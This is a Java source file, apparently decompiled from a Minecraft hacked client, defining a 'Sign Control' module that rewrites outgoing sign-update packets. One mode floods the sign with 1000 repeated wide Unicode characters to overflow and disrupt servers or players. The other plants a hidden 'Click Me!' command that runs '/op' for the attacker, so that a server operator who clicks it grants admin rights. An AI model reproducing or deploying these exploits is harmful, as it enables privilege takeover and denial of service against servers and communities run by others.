package me.remix.module.player;

import me.remix.event.EventHandler;
import me.remix.event.impl.PacketDirection;
import me.remix.module.ClientModuleCategory;
import me.remix.module.ToggleableModule;
import me.remix.network.packet.DirectionalPacketEntry;
import me.remix.network.protocol.EventTypeSwitchMaps;
import me.remix.setting.Setting;
import me.remix.ui.clickgui.CategoryPanelState;
import me.remix.util.enums.PacketEventType;
import net.minecraft.network.play.client.C12PacketUpdateSign;
import net.minecraft.util.ChatComponentText;
import net.minecraft.util.IChatComponent;
import net.minecraft.util.IChatComponent.Serializer;

public final class SignControl extends ToggleableModule {
   private final String overflowSignText;
   private final Setting<PacketEventType> modeSetting;

   @EventHandler(mc = DirectionalPacketEntry.class)
   public void onPacket(DirectionalPacketEntry iq) {
      if (iq.getPacketDirection() == PacketDirection.SENT && iq.getPacket() instanceof C12PacketUpdateSign) {
         C12PacketUpdateSign var3 = (C12PacketUpdateSign)iq.getPacket();
         switch (EventTypeSwitchMaps.PACKET_EVENT_TYPE_ORDINALS[this.modeSetting.getModeValue().ordinal()]) {
            case 1:
               ChatComponentText var4 = new ChatComponentText(this.overflowSignText);
               var3 = new C12PacketUpdateSign(var3.getPosition(), new IChatComponent[]{var4, var4, var4, var4});
               break;
            case 2:
               ChatComponentText var5 = new ChatComponentText("");
               String var6 = String.format(
                  "{\"clickEvent\":{\"action\":\"run_command\",\"value\":\"%s\"},\"text\":\"Click Me!\"}", "/op " + minecraft.thePlayer.getName()
               );
               var3 = new C12PacketUpdateSign(var3.getPosition(), new IChatComponent[]{Serializer.jsonToComponent(var6), var5, var5, var5});
         }

         iq.setPacket(var3);
      }
   }

   public SignControl() {
      super("SignControl", new CategoryPanelState(ClientModuleCategory.MOVEMENT).setVisible(false));
      PacketEventType.getEventId();
      this.modeSetting = new Setting<>("Mode", this, PacketEventType.lastValue);
      this.setDisplayName("Sign Control");
      StringBuilder var2 = new StringBuilder();

      for (int var3 = 0; var3 < 1000; var3++) {
         var2.append("﷽");
      }

      this.overflowSignText = var2.toString();
   }

   @Override
   public String getSuffix() {
      return this.modeSetting.getModeValue().getDisplayName();
   }
}
